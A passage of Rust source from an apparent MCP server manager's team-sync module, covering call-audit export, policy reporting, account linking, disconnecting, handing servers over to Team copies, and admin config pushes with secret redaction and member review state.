    let inputs = report_inputs_hash(&(
        &conn.team_id,
        cursor,
        sorted(team_servers.iter().cloned()),
        &all_ids,
    ));
    if report_is_idle("calls", stamp.as_ref(), inputs) {
        return Ok(());
    }
    // An unreadable audit log is not "no new calls". Skip this cycle rather
    // than POST an empty batch that would advance nothing honestly (SBS-873).
    let Ok(lines) = crate::audit::read_recent(usize::MAX) else {
        return Ok(());
    };
    let lines = canonical_team_audit(&lines, &all_ids, &conn.team_id);
    let mut batch: Vec<Value> = Vec::new();
    let mut max_ts = cursor;
    for line in &lines {
        let ts = line.get("ts").and_then(|v| v.as_u64()).unwrap_or(0);
        if ts <= cursor {
            continue;
        }
        let server = line.get("server").and_then(|v| v.as_str()).unwrap_or("");
        if !team_servers.contains(server) {
            continue;
        }
        // Skip governance-only held/approval rows that aren't real tool executions with ok/duration.
        // Still export held=true ok rows if they have tool — org may want to see denials. Include all with tool.
        let tool = line.get("tool").and_then(|v| v.as_str()).unwrap_or("");
        if tool.is_empty() {
            continue;
        }
        let mut ev = json!({
            "ts": ts,
            "server": server,
            "tool": tool,
            "ok": line.get("ok").and_then(|v| v.as_bool()).unwrap_or(false),
        });
        if let Some(ms) = line.get("durationMs").and_then(|v| v.as_u64()) {
            ev["durationMs"] = json!(ms);
        }
        if let Some(h) = line.get("argsHash").and_then(|v| v.as_str()) {
            ev["argsHash"] = json!(h);
        }
        if let Some(c) = line.get("client").and_then(|v| v.as_str()) {
            ev["client"] = json!(c);
        }
        batch.push(ev);
        max_ts = max_ts.max(ts);
        if batch.len() >= 200 {
            break;
        }
    }
    if batch.is_empty() {
        remember_report_idle("calls", stamp, inputs);
        return Ok(());
    }
    if let Ok(true) = post_call_events(&conn.server_url, &conn.team_id, token, &batch) {
        crate::registry::update(|reg| {
            if let Some(t) = reg.team.as_mut() {
                if t.team_id == conn.team_id {
                    t.call_audit_export_cursor = Some(max_ts);
                }
            }
            Ok(())
        })?;
    }
    Ok(())
}

fn post_call_events(
    server_url: &str,
    team_id: &str,
    token: &str,
    events: &[Value],
) -> Result<bool, String> {
    require_secure_team_url(server_url)?;
    let url = format!("{}/teams/{}/call-events", base(server_url), team_id);
    let body = json!({ "events": events });
    match agent(server_url)
        .post(&url)
        .set_header("authorization", &format!("Bearer {token}"))
        .send_json(body)
        .retain_status_body()
    {
        Ok(resp) => {
            require_no_redirect(resp)?;
            Ok(true)
        }
        Err(crate::http_client::Error::Status(404 | 405, _)) => Ok(false),
        Err(e) => Err(stringify(e)),
    }
}

/// Report this member's as-enforced screening policy to the team server once per sync cycle.
/// Deduped by receipt hash, with a 12h heartbeat so `policy_status_at` stays fresh. Best-effort.
fn report_policy_status(conn: &TeamConnection, token: &str) -> Result<(), String> {
    use crate::instructions;
    let (receipt_json, fingerprint, reported, reported_at) = {
        let reg = crate::registry::load()?;
        match reg.team.as_ref() {
            Some(t) if t.team_id == conn.team_id => {}
            _ => return Ok(()),
        }
        let receipt = build_policy_receipt(&reg);
        let Ok(receipt_json) = serde_json::to_value(&receipt) else {
            return Ok(());
        };
        let fingerprint = instructions::content_hash(&receipt_json.to_string());
        let (reported, reported_at) = reg
            .team
            .as_ref()
            .map(|t| (t.team_policy_reported.clone(), t.team_policy_reported_at))
            .unwrap_or((None, None));
        (receipt_json, fingerprint, reported, reported_at)
    };
    if receipt_fresh(reported.as_deref(), reported_at, &fingerprint) {
        return Ok(());
    }
    let day = usage_report::utc_day_back(0);
    if let Ok(true) = post_usage_day(
        &conn.server_url,
        &conn.team_id,
        token,
        &day,
        Vec::new(),
        None,
        Some(&receipt_json),
    ) {
        let at = now_ms();
        crate::registry::update(|reg| {
            if let Some(t) = reg.team.as_mut() {
                if t.team_id == conn.team_id {
                    t.team_policy_reported = Some(fingerprint.clone());
                    t.team_policy_reported_at = Some(at);
                }
            }
            Ok(())
        })?;
    }
    Ok(())
}

/// Leave the team: remove its merged servers, clear the connection and the token.
/// Prove possession of an existing accountless seat without disclosing its bearer.
/// Browser authentication and explicit confirmation complete the association.
pub fn account_link() -> Result<String, String> {
    let conn = crate::registry::load()?
        .team
        .ok_or("not connected to a team")?;
    require_secure_team_url(&conn.server_url)?;
    let token = load_token()?.ok_or("Sync sign-in is missing from this machine. Sign in again.")?;
    let response = agent(&conn.server_url)
        .post(&format!(
            "{}/teams/{}/account-link",
            base(&conn.server_url),
            conn.team_id
        ))
        .set_header("authorization", &format!("Bearer {token}"))
        .send_json(json!({}))
        .retain_status_body()
        .map_err(stringify)?;
    let body: Value = require_no_redirect(response)?
        .into_body()
        .with_config()
        .limit(u64::MAX)
        .read_json()
        .map_err(|e| e.to_string())?;
    let url = body
        .get("url")
        .and_then(Value::as_str)
        .ok_or("invalid account-link response")?;
    // A control plane may not redirect a bearer-derived grant to an unrelated origin.
    let expected = url::Url::parse(&conn.server_url).map_err(|e| e.to_string())?;
    let actual = url::Url::parse(url).map_err(|e| e.to_string())?;
    if expected.origin() != actual.origin() {
        return Err("account link origin does not match your Teams server".into());
    }
    Ok(url.to_string())
}

/// Leave the team. `Ok(Some(warning))` when the team is gone but its access token
/// could not be removed from the keychain, so the shells can say so.
pub fn disconnect() -> Result<Option<String>, String> {
    // Capture the recorded instructions files before clearing the connection, so we can delete
    // them AFTER the registry lock releases (FS side-effects on external client files don't
    // belong inside the lock — same discipline as the writer and `report_usage`).
    // Captured INSIDE the update that clears the connection, not by a separate load before
    // it: a lost-race adoption (`record_applied_instructions`) can append a path to the record
    // between a load and the clear, and a list read before it would not have that path, so
    // the block it names would survive the disconnect with nothing left that would ever clean
    // it. Under the lock the adoption either landed already (and is in this list) or sees no
    // team and removes its own block.
    let (_, instr_targets) = crate::registry::update(|reg| {
        let targets = reg
            .team
            .as_ref()
            .map(|t| t.team_instructions_targets.clone())
            .unwrap_or_default();
        if let Some(conn) = reg.team.clone() {
            remove_team(reg, &conn.team_id);
        }
        reg.team = None;
        Ok(targets)
    })?;
    for path in &instr_targets {
        // Leaving the team clears the record either way, so there is nothing to carry a failure
        // forward into. Same pre-existing behaviour as `apply_instructions_to`.
        let _ = crate::instructions::remove_recorded(
            std::path::Path::new(path),
            crate::instructions::Scope::Team,
        );
    }
    Ok(clear_token().err().map(|error| token_left_warning(&error)))
}

fn token_left_warning(error: &str) -> String {
    crate::i18n::trf(
        "Left the team, but its access token could not be removed from the keychain: {value1}. It is not used while you are not on a team, and joining again replaces it.",
        &[("value1", error)],
    )
}

/// Lock both namespaces before acquiring the registry lock or changing vault ownership.
fn lock_handoff_authentication(
    reg: &Registry,
    personal: &[String],
) -> Result<Vec<crate::registry_controller::AuthMutationLock>, String> {
    let team = reg.team.as_ref().ok_or("Not connected to a team")?;
    let mut ids = personal.to_vec();
    ids.extend(
        team.managed_server_ids
            .iter()
            .filter(|(_, original)| personal.contains(original))
            .map(|(managed, _)| managed.clone()),
    );
    ids.sort();
    ids.dedup();
    ids.iter()
        .map(|id| crate::registry_controller::acquire_auth_owner_lock(id))
        .collect()
}

/// Explicit, profile-local handoff to an identical definition. Originals stay saved.
pub fn use_managed_server(managed_id: &str) -> Result<Registry, String> {
    let before = crate::registry::load()?;
    let personal = before
        .team
        .as_ref()
        .and_then(|t| t.managed_server_ids.get(managed_id))
        .ok_or("Managed identity unavailable")?
        .clone();
    let selected = vec![personal.clone()];
    let fingerprint = publisher_fingerprint(&before, &selected)?;
    let _authentication = lock_handoff_authentication(&before, &selected)?;
    let (reg, ()) = crate::registry::update(|reg| {
        if publisher_fingerprint(reg, &selected)? != fingerprint
            || reg
                .team
                .as_ref()
                .and_then(|t| t.managed_server_ids.get(managed_id))
                != Some(&personal)
        {
            return Err(
                "Your team, profile or personal server changed. Review the switch again.".into(),
            );
        }
        let profile = reg.active_profile_id();
        apply_use_managed(reg, managed_id, &profile)
    })?;
    Ok(reg)
}

fn apply_use_managed(reg: &mut Registry, managed_id: &str, profile: &str) -> Result<(), String> {
    if server_change_held(reg, managed_id) {
        return Err("Review this change in Teams before using it.".into());
    }
    let team = reg.team.as_ref().ok_or("not connected to a team")?;
    let personal_id = team
        .managed_server_ids
        .get(managed_id)
        .ok_or("managed identity unavailable")?
        .clone();
    let managed = reg
        .servers
        .iter()
        .find(|s| {
            s.id == managed_id && s.source.as_deref() == Some(&format!("team:{}", team.team_id))
        })
        .ok_or("managed server unavailable")?
        .clone();
    let personal = reg
        .servers
        .iter()
        .find(|s| s.id == personal_id && !s.source.as_deref().unwrap_or("").starts_with("team:"))
        .ok_or("personal original unavailable")?
        .clone();
    if consent_fingerprint(&managed) != consent_fingerprint(&personal)
        || serde_json::to_value(&managed.client_credentials).ok()
            != serde_json::to_value(&personal.client_credentials).ok()
    {
        return Err("The managed definition differs from your personal server. Complete its setup separately before using the Team copy.".into());
    }
    if !reg.profiles.iter().any(|p| p.id == profile) {
        return Err("local access context unavailable".into());
    }
    crate::local_auth::ensure_unconfigured(reg, &managed)?;
    // One local vault owner also shares OAuth refresh state and its lock.
    // Inline non-secret launch/env values remain local on the managed entry.
    let already_bound = crate::local_auth::owner_in(reg, managed_id)? != managed_id;
    if !already_bound {
        if let Some(server) = reg.servers.iter_mut().find(|s| s.id == managed_id) {
            for env in &mut server.env {
                if let Some(original) = personal.env.iter().find(|v| v.key == env.key) {
                    env.secret = original.secret;
                    env.value = original.value.clone();
                }
            }
            server.launch = personal.launch.clone();
        }
    }
    crate::local_auth::bind(reg, &managed, &personal)?;
    let personal_scope = reg
        .profiles
        .iter()
        .find(|p| p.id == profile)
        .and_then(|p| p.tool_scope.get(&personal.id))
        .cloned();
    if let Some(scope) = personal_scope {
        if let Some(p) = reg.profiles.iter_mut().find(|p| p.id == profile) {
            let scope = match p.tool_scope.get(managed_id) {
                Some(team_scope) => scope
                    .into_iter()
                    .filter(|tool| team_scope.contains(tool))
                    .collect(),
                None => scope,
            };
            p.tool_scope.insert(managed_id.into(), scope);
        }
    }
    // Validate against the existing local vault owner before saving the new binding.
    if personal.launch.is_some() {
        crate::launch_inputs::resolve_args(if already_bound { &managed } else { &personal })?;
    }
    let p = reg
        .profiles
        .iter_mut()
        .find(|p| p.id == profile)
        .ok_or("Profile unavailable")?;
    if !p.enabled_server_ids.iter().any(|id| id == managed_id) {
        p.enabled_server_ids.push(managed_id.into());
    }
    reg.set_server_enabled(profile, managed_id, true)?;
    reg.set_server_enabled(profile, &personal.id, false)?;
    reg.secrets_generation = reg.secrets_generation.wrapping_add(1);
    Ok(())
}

#[derive(Debug, serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PublishResult {
    pub version: i64,
    /// False when every selection was already shared unchanged, so nothing was
    /// uploaded and only the local step ran.
    pub published: bool,
    pub local_setup_error: Option<String>,
    pub handoffs: Vec<LocalHandoff>,
    /// The notice both desktop shells show after sharing.
    pub summary: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub proposal: Option<ConfigProposal>,
}

impl PublishResult {
    /// A whole-set push has no selections and no local handoff.
    pub fn whole_set(outcome: impl Into<PushOutcome>) -> Self {
        let version = match outcome.into() {
            PushOutcome::Published(version) => version,
            PushOutcome::Confirmation(proposal) => {
                return Self {
                    version: proposal.base_version,
                    published: false,
                    local_setup_error: None,
                    handoffs: vec![],
                    summary: "Sent for confirmation".into(),
                    proposal: Some(proposal),
                }
            }
        };
        Self {
            version,
            published: true,
            local_setup_error: None,
            handoffs: Vec::new(),
            summary: publish_summary(version, true, None, &[]),
            proposal: None,
        }
    }

    pub fn needs_attention(&self) -> bool {
        self.local_setup_error.is_some()
            || self
                .handoffs
                .iter()
                .any(|handoff| handoff.outcome == HandoffOutcome::Attention)
    }
}

fn publish_summary(
    version: i64,
    published: bool,
    local_setup_error: Option<&str>,
    handoffs: &[LocalHandoff],
) -> String {
    let mut lines = vec![if published {
        format!("Shared with your team (version {version}).")
    } else {
        format!("Already shared with your team (version {version}). Nothing new was uploaded.")
    }];
    if let Some(error) = local_setup_error {
        lines.push(format!("Local setup needs attention: {error}"));
    }
    lines.extend(
        handoffs
            .iter()
            .map(|handoff| format!("{}: {}", handoff.name, handoff.message)),
    );
    lines.join("\n")
}

/// The one local Team copy of a personal original. Mappings whose Team row is
/// gone are ignored, so a leftover from a deleted definition never decides it.
fn managed_copy_of(reg: &Registry, original: &str) -> Result<String, String> {
    let team = reg.team.as_ref().ok_or("Not connected to a team")?;
    let tag = tag_for(&team.team_id);
    let copies: Vec<&String> = team
        .managed_server_ids
        .iter()
        .filter(|(managed, raw)| {
            raw.as_str() == original
                && reg
                    .servers
                    .iter()
                    .any(|s| &s.id == *managed && is_team_server(s, &tag))
        })
        .map(|(managed, _)| managed)
        .collect();
    match copies.as_slice() {
        [one] => Ok((*one).clone()),
        [] => Err("The Team copy is not available on this device.".into()),
        _ => Err("More than one Team copy matches this server. Review them in Teams.".into()),
    }
}

/// Hand each selected server that is in use in the local access context over to its
/// Team copy. Each selection is staged on its own, so one that needs separate
/// setup leaves the others switched, and a failed one keeps a working route.
/// `before` is the registry the share was confirmed against; `reg` already has
/// the published definitions merged. `predicted` only changes the wording, for
/// the preview's dry run of this same code.
fn stage_publisher_handoffs(
    reg: &mut Registry,
    before: &Registry,
    ids: &[String],
    predicted: bool,
) -> Vec<LocalHandoff> {
    let profile = before.active_profile_id();
    let mut handoffs = Vec::new();
    for id in ids {
        let name = before
            .servers
            .iter()
            .find(|s| &s.id == id)
            .map(|s| s.name.clone())
            .unwrap_or_else(|| id.clone());
        let personal_on = before.enabled_here(id);
        // A personal server that an earlier share handed off is off here only
        // because its Team copy is in use. Re-sharing a change must keep that route.
        let using_team_copy = !personal_on && crate::local_auth::bound_copy_enabled(before, id);
        // Sync may revoke this route after the share was confirmed. A stale
        // handoff snapshot must not turn its personal original back on.
        let removed_shared_route = using_team_copy && managed_copy_of(reg, id).is_err();
        let (outcome, message) = if removed_shared_route {
            (
                HandoffOutcome::NotEnabled,
                "Removed or disabled by the team. Your personal server stays off.".to_string(),
            )
        } else if !personal_on && !using_team_copy {
            (
                HandoffOutcome::NotEnabled,
                if predicted {
                    "Not enabled in this profile, so nothing switches here."
                } else {
                    "Not enabled in this profile, so nothing switched."
                }
                .to_string(),
            )
        } else {
            let mut attempt = reg.clone();
            match managed_copy_of(&attempt, id)
                .and_then(|managed| apply_use_managed(&mut attempt, &managed, &profile))
            {
                Ok(()) => {
                    *reg = attempt;
                    match (using_team_copy, predicted) {
                        (true, true) => (HandoffOutcome::Kept, "This profile keeps using the Team copy.".to_string()),
                        (true, false) => (HandoffOutcome::Kept, "Still uses the Team copy in this profile.".to_string()),
                        (false, true) => (HandoffOutcome::Switched, "This profile switches to the Team copy. Your personal server stays saved and turns off here.".to_string()),
                        (false, false) => (HandoffOutcome::Switched, "Now uses the Team copy in this profile. Your personal server is saved and turned off here.".to_string()),
                    }
                }
                Err(reason) => {
                    let team_on =
                        managed_copy_of(reg, id).is_ok_and(|managed| reg.enabled_here(&managed));
                    let route = if reg.enabled_here(id) {
                        "Your personal server stays on in this profile."
                    } else if team_on {
                        "The Team copy stays on in this profile."
                    } else if reg.set_server_enabled(&profile, id, true).is_ok() {
                        if predicted {
                            "Your personal server turns back on in this profile."
                        } else {
                            "Your personal server is back on in this profile."
                        }
                    } else {
                        "Turn your personal server back on in Servers."
                    };
                    (HandoffOutcome::Attention, format!("{reason} {route}"))
                }
            }
        };
        handoffs.push(LocalHandoff {
            id: id.clone(),
            name,
            outcome,
            message,
        });
    }
    handoffs
}

fn publisher_fingerprint(reg: &Registry, ids: &[String]) -> Result<String, String> {
    let team = reg.team.as_ref().ok_or("Not connected to a team")?;
    let profile = reg
        .profiles
        .iter()
        .find(|p| p.id == reg.active_profile_id())
        .ok_or("Profile unavailable")?;
    let selected = selected_export(reg, ids)?;
    let mut selected_ids = ids.to_vec();
    selected_ids.sort();
    let local: Vec<_> = selected_ids.iter().map(|id| json!({
        "id": id, "enabled": profile.enabled_server_ids.contains(id), "scope": profile.tool_scope.get(id),
    })).collect();
    Ok(crate::audit::args_hash(
        &json!({"selected":selected, "team":team.team_id,
        "origin":team.server_url, "device":team.reporting_device_id, "role":team.role,
        "profile":profile.id, "local":local}),
    ))
}

fn finish_publisher_share(
    reg: &mut Registry,
    before: &Registry,
    ids: &[String],
    version: i64,
) -> Result<Vec<LocalHandoff>, String> {
    if publisher_fingerprint(reg, ids)? != publisher_fingerprint(before, ids)?
        || reg.team.as_ref().map(|t| t.last_version) != Some(version)
    {
        return Err("Your team, profile or selected definitions changed. Review local setup below; the shared update is already saved.".into());
    }
    Ok(stage_publisher_handoffs(reg, before, ids, false))
}

/// Merge only explicitly selected personal definitions. Never remove unrelated remote entries.
fn selected_export(reg: &Registry, ids: &[String]) -> Result<Value, String> {
    if ids.is_empty() {
        return Err("Select at least one personal server to share.".into());
    }
    let exported = team_server_export(reg);
    let index = server_index(&exported)?;
    let mut selected = BTreeMap::new();
    for id in ids {
        let server = index
            .get(id)
            .ok_or("A selected personal server is no longer available. Review again.")?;
        selected.insert(id.clone(), (*server).clone());
    }
    Ok(Value::Array(selected.into_values().collect()))
}
fn same_display_name(a: &str, b: &str) -> bool {
    a.trim().to_lowercase() == b.trim().to_lowercase()
}

/// A local-only hint for the share picker, from the last sync: whether this
/// personal server already has a Team copy here and whether it is in use, or
/// whether a different Team server has the same name. The React picker applies
/// the same rules.
pub fn personal_share_hint(reg: &Registry, personal: &ServerEntry) -> Option<&'static str> {
    if personal.unknown_fields.get("teamRouteRemoved") == Some(&json!(true))
        && !reg.enabled_here(&personal.id)
    {
        return Some("Removed or disabled by the team. Your personal server stays off.");
    }
    if let Ok(copy) = managed_copy_of(reg, &personal.id) {
        return Some(if reg.enabled_here(&copy) {
            "Shared. The Team copy is in use in this profile."
        } else {
            "Shared. The Team copy is not in use in this profile."
        });
    }
    let tag = tag_for(&reg.team.as_ref()?.team_id);
    reg.servers
        .iter()
        .any(|s| is_team_server(s, &tag) && same_display_name(&s.name, &personal.name))
        .then_some(
            "The team has a different server with this name. Sharing adds a separate definition.",
        )
}

/// The preview's explanation for each selection, including a dry run of the local
/// handoff: `published`, as the service will store it, is merged into a copy of the
/// registry exactly as the sync after publishing merges it, then the same staging
/// code runs on that copy.
fn share_selections(
    reg: &Registry,
    remote: &Value,
    selected: &Value,
    published: &Value,
) -> Result<Vec<ShareSelectionPreview>, String> {
    let team_id = reg
        .team
        .as_ref()
        .ok_or("not connected to a team")?
        .team_id
        .clone();
    let remote = server_index(remote)?;
    let published_servers = server_index(&published["servers"])?;
    let selected = server_index(selected)?;
    let ids: Vec<String> = selected.keys().cloned().collect();
    let mut simulated = reg.clone();
    // Merge what the service will store, as the sync after publishing does.
    apply_team_config(&mut simulated, &team_id, &stored_definition(published));
    let local = stage_publisher_handoffs(&mut simulated, reg, &ids, true);
    Ok(selected
        .iter()
        .zip(local)
        .map(|((id, server), local)| {
            let name = preview_name(server, id);
            let (team_change, team_detail) = match remote.get(id) {
                None => ("New", "Adds a new Team definition."),
                Some(current) if !same_definition(current, published_servers[id]) => (
                    "Update",
                    "Replaces the Team definition with the same server ID. Members review the change before it runs for them.",
                ),
                Some(_) => (
                    "Already shared",
                    "The Team already has this exact definition, so nothing changes for the team.",
                ),
            };
            let notes = remote
                .iter()
                .filter(|(other, definition)| {
                    *other != id && same_display_name(&preview_name(definition, other), &name)
                })
                .map(|(other, definition)| {
                    format!(
                        "The team also has a separate definition named {} (ID {other}). It stays separate because sharing matches server IDs, not names.",
                        preview_name(definition, other)
                    )
                })
                .collect();
            ShareSelectionPreview {
                id: id.clone(),
                name,
                team_change: team_change.into(),
                team_detail: team_detail.into(),
                notes,
                local,
            }
        })
        .collect())
}

fn additive_server_set(remote: &Value, selected: &Value) -> Result<Value, String> {
    let mut merged: BTreeMap<String, Value> = server_index(remote)?
        .into_iter()
        .map(|(id, s)| (id, s.clone()))
        .collect();
    for (id, server) in server_index(selected)? {
        // The desktop owns only the fields in its export. Keep dashboard notes,
        // disablement and future metadata even when updating this same identity.
        let mut definition = merged.remove(&id).unwrap_or_else(|| json!({}));
        definition
            .as_object_mut()
            .unwrap()
            .extend(server.as_object().unwrap().clone());
        merged.insert(id, definition);
    }
    Ok(Value::Array(merged.into_values().collect()))
}
pub fn preview_push_selected(ids: &[String]) -> Result<PushPreview, String> {
    let reg = crate::registry::load()?;
    let conn = reg.team.as_ref().ok_or("not connected to a team")?;
    if conn.role != "admin" {
        return Err("only a team admin can share servers".into());
    }
    let selected = selected_export(&reg, ids)?;
    let token = load_token()?.ok_or("Sync sign-in is missing from this machine. Sign in again.")?;
    let (version, config) = fetch_config_for_update(&conn.server_url, &conn.team_id, &token)?;
    let remote = config
        .get("servers")
        .ok_or("team config has no server list")?;
    let merged = additive_server_set(remote, &selected)?;
    let mut preview = build_push_preview(version, remote, &merged)?;
    preview.local_fingerprint = publisher_fingerprint(&reg, ids)?;
    let published = replace_server_set(config.clone(), merged)?;
    preview.selections = share_selections(&reg, remote, &selected, &published)?;
    Ok(preview)
}
pub fn push_selected(
    ids: &[String],
    expected_version: i64,
    fingerprint: &str,
) -> Result<PublishResult, String> {
    let reg = crate::registry::load()?;
    let conn = reg.team.as_ref().ok_or("not connected to a team")?;
    if conn.role != "admin" {
        return Err("only a team admin can share servers".into());
    }
    let selected = selected_export(&reg, ids)?;
    if publisher_fingerprint(&reg, ids)? != fingerprint {
        return Err("Selected servers changed. Review the share again.".into());
    }
    let token = load_token()?.ok_or("Sync sign-in is missing from this machine. Sign in again.")?;
    let (version, config) = fetch_config_for_update(&conn.server_url, &conn.team_id, &token)?;
    if version != expected_version {
        return Err(STALE_PUSH_MESSAGE.into());
    }
    let remote = config
        .get("servers")
        .ok_or("team config has no server list")?;
    let servers = additive_server_set(remote, &selected)?;
    // Re-sharing definitions the Team already has unchanged only runs the local step.
    let before = server_index(remote)?;
    let published = server_index(&servers)?.iter().any(|(id, server)| {
        before
            .get(id)
            .is_none_or(|current| !same_definition(current, server))
    });
    let version = if published {
        let config = replace_server_set(config, servers)?;
        match push_config(&conn.server_url, &conn.team_id, &token, &config, version)? {
            PushOutcome::Published(version) => version,
            outcome @ PushOutcome::Confirmation(_) => return Ok(PublishResult::whole_set(outcome)),
        }
    } else {
        version
    };
    let mut handoffs = Vec::new();
    let local_setup_error = (|| {
        sync_now()?;
        let applied = crate::registry::load()?;
        let _authentication = lock_handoff_authentication(&applied, ids)?;
        let (_, staged) = crate::registry::update(|current| {
            if current.team.as_ref().map(|t| &t.managed_server_ids)
                != applied.team.as_ref().map(|t| &t.managed_server_ids)
            {
                return Err("Team server identities changed. Review local setup again.".into());
            }
            finish_publisher_share(current, &reg, ids, version)
        })?;
        handoffs = staged;
        Ok::<_, String>(())
    })()
    .err();
    let summary = publish_summary(version, published, local_setup_error.as_deref(), &handoffs);
    Ok(PublishResult {
        version,
        published,
        local_setup_error,
        handoffs,
        summary,
        proposal: None,
    })
}

/// Admin: preview replacing the remote config's server list with the current local server set.
/// The returned version and fingerprint bind the later confirmation to exactly what was shown.
pub fn preview_push_current() -> Result<PushPreview, String> {
    let reg = crate::registry::load()?;
    let conn = reg.team.clone().ok_or("not connected to a team")?;
    if conn.role != "admin" {
        return Err("only a team admin can push the shared config".into());
    }
    let token = load_token()?.ok_or("Sync sign-in is missing from this machine. Sign in again.")?;
    let local_servers = team_server_export(&reg);
    let (base_version, remote_config) =
        fetch_config_for_update(&conn.server_url, &conn.team_id, &token)?;
    build_push_preview(
        base_version,
        remote_config
            .get("servers")
            .ok_or("team server returned a config without a server list")?,
        &local_servers,
    )
}

/// Admin: replace only the remote config's server list with the current local server set.
/// The user's own servers only (team-sourced ones are excluded), secret values never sent.
/// Every other remote field is retained and the fetched version protects against stale writes.
pub fn push_current(
    expected_base_version: i64,
    expected_local_fingerprint: &str,
) -> Result<PushOutcome, String> {
    let reg = crate::registry::load()?;
    let conn = reg.team.clone().ok_or("not connected to a team")?;
    if conn.role != "admin" {
        return Err("only a team admin can push the shared config".into());
    }
    let token = load_token()?.ok_or("Sync sign-in is missing from this machine. Sign in again.")?;
    let servers = team_server_export(&reg);
    if crate::audit::args_hash(&servers) != expected_local_fingerprint {
        return Err(
            "Your local server set changed after the preview. Review the update again before saving."
                .into(),
        );
    }
    let (base_version, remote_config) =
        fetch_config_for_update(&conn.server_url, &conn.team_id, &token)?;
    if base_version != expected_base_version {
        return Err(STALE_PUSH_MESSAGE.into());
    }
    let cfg = replace_server_set(remote_config, servers)?;
    push_config(&conn.server_url, &conn.team_id, &token, &cfg, base_version)
}

/// Build the server list an admin pushes: the user's own servers (not team-sourced), with
/// env keys but no secret values. Governance lives on the server and is retained from the
/// preflight GET rather than inferred from one admin's local safety preferences.
fn team_server_export(reg: &Registry) -> Value {
    let servers: Vec<Value> = reg
        .servers
        .iter()
        // The member's own servers only: exclude team-sourced ones (avoid echoing the
        // team's set back), AND Toolport's own gateway entry — it's the local infra
        // process, not a shareable MCP server, so pushing it added a bogus
        // "conduit-gateway.exe" server to every teammate.
        .filter(|s| {
            let own = s.source.as_deref().map(|x| !x.starts_with("team:")).unwrap_or(true);
            own && !crate::clients::is_gateway_server(s)
        })
        .map(|s| {
            // Same secret-stripping as the public share path (build_export): env
            // values are already dropped below, but a credential can also ride in an
            // inline-connection-string arg or in URL userinfo. Redact both, or the
            // admin push leaks them to the org control plane and every teammate.
            let args: Vec<String> = s
                .args
                .iter()
                .zip(crate::registry::secret_arg_mask(&s.args))
                .map(|(a, secret)| {
                    if secret && a != "<launch-input>" {
                        "<redacted>".to_string()
                    } else {
                        a.clone()
                    }
                })
                .collect();
            // A key in the URL's path or query is a secret value too: replaced
            // with a placeholder like a public share, then any registered value.
            let url = s.url.as_deref().map(crate::secret_redact::redact_config_url);
            serde_json::json!({
                "id": s.id,
                "name": s.name,
                "transport": s.transport,
                "command": s.command,
                "args": args,
                "launch": s.launch.as_ref().map(|launch| launch.without_values()),
                "cwd": s.cwd,
                "url": url,
                "env": s.env.iter().map(|e| { let mut value = serde_json::json!({ "key": e.key, "secret": e.secret }); if let Some(source) = e.unknown_fields.get("source") { value["source"] = source.clone(); } value }).collect::<Vec<_>>(),
                "headerKeys": s.unknown_fields.get("headerKeys"),
                "disabledTools": s.disabled_tools,
                "requestTimeoutMs": s.request_timeout_ms,
                "initializeTimeoutMs": s.initialize_timeout_ms,
                // Non-secret by construction: client id, method and scopes only.
                // The client SECRET is vaulted per member and is never in this
                // payload, so a teammate importing this gets a server that tells
                // them to add their own secret rather than one that silently falls
                // back to an interactive browser flow they cannot complete.
                "clientCredentials": s.client_credentials.clone().map(|mut c| {
                    c.strip_secret_fields();
                    c
                }),
            })
        })
        .collect();
    Value::Array(servers)
}

// Stored in TeamConnection's forward-compatible fields. Older registry readers preserve
// this state and the existing server review flag, so no schema migration is needed.
const MEMBER_REVIEW_FIELD: &str = "memberReview";
const HELD_CHANGE_FIELD: &str = "teamHeldChange";

#[derive(Debug, Clone, Default, serde::Serialize, serde::Deserialize)]
#[serde(default, rename_all = "camelCase")]
pub struct MemberReview {
    accepted: BTreeMap<String, Value>,
    latest: BTreeMap<String, Value>,
    pub pending: BTreeMap<String, MemberChange>,
    rejected: BTreeMap<String, Vec<String>>,
    pub accepted_version: i64,
    version: i64,
    instructions_version: i64,
    accepted_instructions_version: i64,
    held_access: BTreeMap<String, HeldAccess>,
}

#[derive(Debug, Clone, Default, serde::Serialize, serde::Deserialize)]
#[serde(default, rename_all = "camelCase")]
struct HeldAccess {
    existed: bool,
    enabled: bool,
    profiles: Vec<String>,
}

#[derive(Debug, Clone, Default, serde::Serialize, serde::Deserialize)]
#[serde(default, rename_all = "camelCase")]
pub struct MemberChange {
    pub key: String,
    pub title: String,
    pub hash: String,
    pub fields: Vec<MemberChangeField>,
    pub labels: Vec<Value>,
    before: Value,
    after: Value,
}

#[derive(Debug, Clone, Default, serde::Serialize, serde::Deserialize)]
pub struct MemberChangeField {
    pub field: String,
    pub before: String,
    pub after: String,
}

pub fn member_review(reg: &Registry) -> Result<MemberReview, String> {
    match reg
        .team
        .as_ref()
        .and_then(|t| t.unknown_fields.get(MEMBER_REVIEW_FIELD))
    {
        Some(value) => serde_json::from_value(value.clone()).map_err(|_| {
            "Team review state could not be read. Reconnect before accepting changes.".into()
        }),
        None => Ok(MemberReview::default()),
    }
}

fn save_member_review(reg: &mut Registry, review: &MemberReview) {
    if let Some(team) = &mut reg.team {
        team.unknown_fields
            .insert(MEMBER_REVIEW_FIELD.into(), json!(review));
    }
}

fn review_items(config: &Value) -> BTreeMap<String, Value> {
    let mut items = BTreeMap::new();
    for server in config["servers"].as_array().into_iter().flatten() {
        if let Some(id) = team_entry_original_id(server) {
            let key = format!("server:{id}");
            // Duplicate identities are blocked by the existing merge. Never approve one
            // ambiguous definition while displaying another.
            if items.insert(key.clone(), server.clone()).is_some() {
                items.insert(key, Value::Null);
            }
        }
    }
    items.insert(
        "instructions".into(),
        desired_instructions(config).map_or(Value::Null, |s| json!(s)),
    );
    let screening = config.get("screeningPolicy").cloned().unwrap_or(json!({}));
    let screening = if screening.is_object() {
        screening
    } else {
        json!({"minSafetyLevel":"strict"})
    };
    items.insert(
        "policy".into(),
        json!({
            "denyDestructive": config["denyDestructive"].as_bool().unwrap_or(false),
            "screeningPolicy": screening,
            "rateLimits": config.get("rateLimits").cloned().unwrap_or(json!([])),
            "secretSources": config.get("secretSources").cloned().unwrap_or(Value::Null),
        }),
    );
    items.insert(
        "callAuditExport".into(),
        json!(config["callAuditExport"].as_bool().unwrap_or(false)),
    );
    items
}

fn normalized_server(value: &Value) -> Value {
    match classify_team_server(value, "team:member-review") {
        TeamClass::Ready(entry) | TeamClass::Review(entry) => {
            let mut imported = json!(entry);
            // Tool scopes are applied separately from the imported server entry.
            imported["allowedTools"] = json!(parse_allowed_tools(value));
